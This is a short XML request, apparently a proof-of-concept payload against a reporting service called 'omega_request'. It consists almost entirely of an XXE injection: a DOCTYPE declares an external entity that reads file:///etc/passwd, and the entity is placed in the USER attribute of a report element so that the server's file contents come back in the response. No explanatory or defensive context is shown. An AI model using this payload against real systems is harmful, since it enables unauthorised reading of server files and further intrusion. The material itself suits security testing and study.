<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<omega_request>
  <REPORT NAME="Sheet1" USER="&xxe;" TYPE="PROFORMA" APPLICATION="TAPS EUR" RUNTIME="1" DATASOURCE="Product Balance" ZERO_NULL_AMT="Y" DATEFORMAT="mmddyyyy">
</omega_request>
